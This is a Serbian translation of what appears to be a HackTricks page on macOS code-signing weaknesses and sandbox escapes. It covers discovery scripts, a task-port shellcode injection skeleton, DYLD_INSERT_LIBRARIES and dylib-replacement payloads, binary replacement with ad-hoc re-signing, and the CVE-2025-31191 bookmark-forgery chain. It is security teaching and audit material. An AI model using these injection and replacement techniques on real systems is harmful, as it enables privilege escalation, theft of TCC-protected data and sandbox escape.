# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Slabosti potpisivanja koda u macOS-u i bekstva iz sandboxa

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Binarne datoteke potpisane ad-hoc potpisom

### <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

**Ad-hoc potpisivanje** (`CS_ADHOC`) kreira potpis koda **bez lanca sertifikata**. Potpis i dalje sadrži heš potpisanog koda, pa validacija može da otkrije izmene, ali ne pruža identitet programera koji druga komponenta može da proveri. Zamenom i ponovnim potpisivanjem izvršne datoteke dobija se drugačiji CodeDirectory/CDHash.<sup>[[1]](#references)[[4]](#references)</sup>

Na Mac računarima sa Apple Silicon čipom, sve izvršne datoteke moraju imati najmanje ad-hoc potpis. Zato ćete ad-hoc potpise naći u mnogim razvojnim alatima, Homebrew paketima i uslužnim alatima trećih strana.

### <span class="translation-source-anchor" id="why-this-matters"></span>Zašto je ovo važno

- **Nema identiteta potpisnika koji se može proveriti** — provere koje prihvataju samo putanju, ad-hoc status ili identifikator koji nije vezan za konkretnu vrednost ne mogu da utvrde ko je napravio binarnu datoteku.
- Ad-hoc binarne datoteke trećih strana na **privilegovanim lokacijama** (FDA, demoni, pomoćni programi) prioritetne su mete ako je njihova datoteka ili nadređeni direktorijum moguće menjati.
- Provera CDHash-a, designated-requirement-a ili TCC-a zasnovana na zahtevu **uočava** zamenu. Pravilo zasnovano na putanji možda je neće uočiti; proverite stvarni zahtev i ponovo testirajte dozvolu umesto da pretpostavite da ostaje važeća posle ponovnog potpisivanja.

### <span class="translation-source-anchor" id="discovery"></span>Откривање

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Napad: zamena binarne datoteke

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Procesi nad kojima je dozvoljeno otklanjanje grešaka (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Osnovne informacije

Pravo **`com.apple.security.get-task-allow`** (ili zastavica `CS_GET_TASK_ALLOW`) omogućava ovlašćenom programu za otklanjanje grešaka da pribavi port zadatka procesa čak i kada bi Hardened Runtime to uobičajeno sprečio. Uspešan program za otklanjanje grešaka može da čita memoriju, menja registre, ubacuje kod i kontroliše izvršavanje.<sup>[[3]](#references)</sup>

Ovo je predviđeno **samo za razvojne verzije**. Ipak, neke binarne datoteke trećih strana isporučuju se sa ovim pravom i u produkcionim verzijama.

> [!CAUTION]
> Produkcijska binarna datoteka sa `get-task-allow` predstavlja moćnu osnovu za eksploataciju. `taskgated`, identitet pozivaoca, sandbox, prava programa za otklanjanje grešaka i ovlašćenje za Developer Tools i dalje utiču na to da li određeni klijent može da pribavi port zadatka; testirajte i sa `lldb`/`debugserver` i sa predviđenim programom za ubacivanje koda. Kada povezivanje uspe, ubačeni kod se izvršava sa pravima, TCC dozvolama i bezbednosnim kontekstom ciljnog procesa.

### <span class="translation-source-anchor" id="discovery-1"></span>Откривање

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Napad: ubacivanje koda preko porta zadatka

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Bez provere biblioteka i uz DYLD okruženje

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Uklanjanje validacije biblioteka tokom izvršavanja

Privatno pravo **`com.apple.private.security.clear-library-validation`** ne onemogućava validaciju biblioteka pri pokretanju procesa. Umesto toga, ono omogućava procesu da tokom izvršavanja pozove `csops(..., CS_OPS_CLEAR_LV, ...)` nad samim sobom. XNU zatim uklanja `CS_REQUIRE_LV | CS_FORCED_LV`, pod uslovom da pozivalac ima to pravo i ispunjava dodatne provere rukovaoca. Zbog toga proces može postati pogodna meta za ubacivanje biblioteka tek kada stigne do putanje koda koja uklanja validaciju biblioteka.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Kobna kombinacija

Kada binarna datoteka ima **oba**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (učitava bilo koju dylib biblioteku)
- `com.apple.security.cs.allow-dyld-environment-variables` (prihvata DYLD promenljive okruženja)

Ovo je visokovredna kombinacija za ubacivanje koda, jer Hardened Runtime dozvoljava i nepouzdanu biblioteku i DYLD promenljivu okruženja. Kontekst pokretanja i dalje može da ukloni DYLD promenljive (na primer, kod zaštićenih ili privilegovanih putanja izvršavanja), zato proverite tačan način pozivanja umesto da pretpostavite da je par prava bezuslovno dovoljan.

### <span class="translation-source-anchor" id="discovery-2"></span>Откривање

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Napad: ubacivanje pomoću DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Privremeni izuzeci u sandboxu

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Kako slabe sandbox

Privremeni izuzeci u sandboxu (`com.apple.security.temporary-exception.*`) prave rupe u App Sandboxu:<sup>[[2]](#references)</sup>

| Izuzetak | Šta omogućava |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Povezivanje sa sistemskim XPC/Mach servisima |
| `temporary-exception.files.absolute-path.read-write` | Čitanje i pisanje datoteka izvan kontejnera aplikacije |
| `temporary-exception.iokit-user-client-class` | Otvaranje korisničkih veza sa IOKit-om |
| `temporary-exception.shared-preference.read-only` | Čitanje podešavanja drugih aplikacija |
| `temporary-exception.files.home-relative-path.read-write` | Pristup putanjama u odnosu na `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-lookup izuzeci = primitiv za bekstvo iz sandboxa

Najopasniji izuzetak je **mach-lookup** — omogućava aplikaciji u sandboxu da komunicira sa privilegovanim demonima:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Napad: izlazak iz sandboxa preko Mach-lookup-a

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Provere potpisivanja koda nisu isto što i integritet XPC klijenta

XPC servis može da autentifikuje vezu tako što iz svog audit tokena izvuče stanje potpisivanja koda i prihvati Apple-ov **platformski binarni fajl** ili klijenta sa oznakom `CS_REQUIRE_LV`/`CS_FORCED_LV`. Ove provere opisuju izvršnu datoteku i odabrane oznake procesa; one ne dokazuju da trenutni adresni prostor sadrži isključivo pouzdan kod. Istraživanje ImageCapture servisa pokazalo je da injektabilni Apple-ov binarni fajl, kao što je `/bin/ls`, može da učita napadačevu dylib biblioteku preko promenljive `DYLD_INSERT_LIBRARIES`, a zatim da se poveže kao platformski klijent. Naknadna provera oznaka validacije biblioteka takođe je zaobiđena pre nego što je Apple promenio servis tako da u macOS-u 15 zahteva svoje privatno pravo za autorizaciju.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Ofanzivni tok provere

1. Obrnuto analizirajte `listener:shouldAcceptNewConnection:` (ili ekvivalentni XPC rukovalac nižeg nivoa) i utvrdite koje odluke se zasnivaju samo na `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` ili `CS_FORCED_LV`.
2. Nabrojte klijente koje je potpisao Apple i koji mogu da komuniciraju preko protokola, a zatim proverite Hardened Runtime i prava. Sam platformski potpis nije dokaz da je DYLD injektovanje blokirano.
3. Testirajte kandidata na **ciljnoj verziji macOS-a**. Ako se konstruktorska dylib biblioteka učita, uspostavite vezu sa servisom iz tog konstruktora kako bi audit token pripadao prihvaćenom platformskom procesu.
4. Ponovo testirajte svaku zakrpu proizvođača: dodavanje još jedne promenljive oznake statusa procesa istoj odluci o autorizaciji možda neće ukloniti primitiv zbunjenog zamenika.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Ponašanje DYLD-a, AMFI pravila i provere na strani servisa menjaju se između izdanja macOS-a. Neuspeh na potpuno ažuriranom računaru ne dokazuje da isti lanac nije uspeo na ranjivom izdanju.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Krivotvorenje obeleživača sa ograničenim pristupom (CVE-2025-31191)

Obeleživači sa ograničenim pristupom čuvaju korisnikov izbor datoteke između pokretanja aplikacije. Proširenje sandboxa vezano je za pokretanje sistema, pa ga `ScopedBookmarkAgent` proverava i pravi dugotrajni obeleživač autentifikovan pomoću HMAC-a; kada aplikacija kasnije predoči taj obeleživač, agent ga proverava i izdaje novo proširenje sandboxa. Tajna za potpisivanje čuva se u privešku za ključeve za prijavu, a ključ za svaku aplikaciju izvodi se pomoću identifikatora paketa.<sup>[[7]](#references)</sup>

Na pogođenim sistemima, ACL priveška za ključeve sprečavao je nepouzdan proces da **čita** tajnu `com.apple.scopedbookmarksagent.xpc`, ali nije sprečavao njeno brisanje. Kompromitovana aplikacija u sandboxu mogla je da zameni stavku poznatom tajnom i ACL-om pod kontrolom napadača, izvede HMAC ključ specifičan za aplikaciju, krivotvori zapise u plist datoteci obeleživača u upisivom kontejneru i zatraži od `ScopedBookmarkAgent` da ih zameni za proširenja koja omogućavaju pristup datotekama. Time je svaka aplikacija u sandboxu koja koristi obeleživače sa ograničenim pristupom mogla da postane sredstvo za izlazak iz sandboxa i proizvoljan pristup datotekama, bez dodatne interakcije sa biračem datoteka. Apple je ispravio problem bezbednosnim ažuriranjima od 31. marta 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Početna procena i lanac napada

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Redosled iskorišćavanja ranjivog računara je sledeći:

1. Ostvarite izvršavanje koda unutar aplikacije u sandboxu koja koristi trajne obeleživače sa ograničenim pristupom.
2. Zamenite agentovu stavku za potpisivanje u Keychain-u poznatom tajnom vrednošću i permisivnom ACL listom.
3. Izračunajte `HMAC-SHA256(key=known_secret, data=bundle_id)` i falsifikujte obeleživač za korisnu putanju u skladištu obeleživača aplikacije u koje može da se upisuje.
4. Pokrenite uobičajeni put razrešavanja obeleživača u aplikaciji kako bi `ScopedBookmarkAgent` vratio sandbox ekstenziju.
5. Iskoristite novostečeni pristup datotekama da biste prepisali izvršnu datoteku ili ciljnu datoteku sa podacima izvan sandboxa, dostupnu tom korisniku.

Ovo je **tehnika za zakrpljene verzije**: koristite je da biste razumeli granicu poverenja i procenili nezakrpljene sisteme, a ne kao pretpostavku o aktuelnim izdanjima. Za aktuelno testiranje usredsredite se na parsiranje obeleživača, povezivanje identiteta, životni ciklus stavki u Keychain-u i ponašanje zbunjenog posrednika oko agenta.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Privatna Apple ovlašćenja

### <span class="translation-source-anchor" id="what-they-are"></span>Шта су они

Entitlements prefiksirani sa `com.apple.private.*` označavaju privatne mogućnosti. **Nemojte zaključivati da ih odobravaju potpisivanje za preduzeća, MDM ili distribucija van App Store-a.** Na macOS-u, ograničeni entitlements zahtevaju odobrenje u profilu za obezbeđivanje; neki javni entitlements za App Sandbox i Hardened Runtime nisu ograničeni. Ključ koji ispiše `codesign` predstavlja tvrdnju, a ne dokaz da ga profil za obezbeđivanje odobrava niti da će zaštićena operacija uspeti.<sup>[[8]](#references)</sup>

Pogledajte [katalog opasnih entitlements](macos-dangerous-entitlements.md) za preduslove specifične za mogućnosti i razliku između entitlements na strani programa za otklanjanje grešaka i onih na strani cilja.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Opasna privatna ovlašćenja

| Ovlašćenje | Mogućnost |
|---|---|
| `com.apple.private.tcc.manager` | Potpuno čitanje i pisanje TCC baze podataka |
| `com.apple.private.tcc.allow` | Pristup određenim TCC uslugama |
| `com.apple.private.security.no-sandbox` | Pokretanje bez sandboxa |
| `com.apple.private.iokit` | Direktan pristup IOKit upravljačkim programima |
| `com.apple.private.kernel.\*` | Pristup interfejsu jezgra |
| `com.apple.private.xpc.launchd.job-label` | Registrovanje i upravljanje launchd zadacima |
| `com.apple.rootless.install` | Pisanje u putanje zaštićene SIP-om |

### <span class="translation-source-anchor" id="discovery-3"></span>Откривање

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Prilagođeni sandbox profili (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Шта су они

Binarne datoteke mogu da sadrže **prilagođene sandbox profile** napisane u SBPL-u (Seatbelt Profile Language). Ovi profili mogu biti restriktivniji ILI **permisivniji** od podrazumevanog App Sandbox-a.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Provera prilagođenih profila

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Putanje biblioteka u koje može da se upisuje

### <span class="translation-source-anchor" id="what-they-are-2"></span>Шта су они

Када бинарни фајл учита динамичку библиотеку са путање у коју тренутни корисник може да **уписује**, библиотека може бити замењена злонамерним кодом.

### <span class="translation-source-anchor" id="discovery-4"></span>Откривање

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Напад: замена dylib библиотеке

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Apple Developer — Водич за потписивање кода](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Песковник апликације](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Овлашћења](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (операције `CS_OPS_*` и `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (обрађивач `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Нова ера заобилажења macOS песковника: истраживање занемарене површине за напад и откривање више од 10 нових рањивости](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Analiza CVE-2025-31191: Izlazak iz macOS sandboxa pomoću bezbednosno ograničenih bookmarkova](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Uvid u potpisivanje koda: profili za obezbeđivanje](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
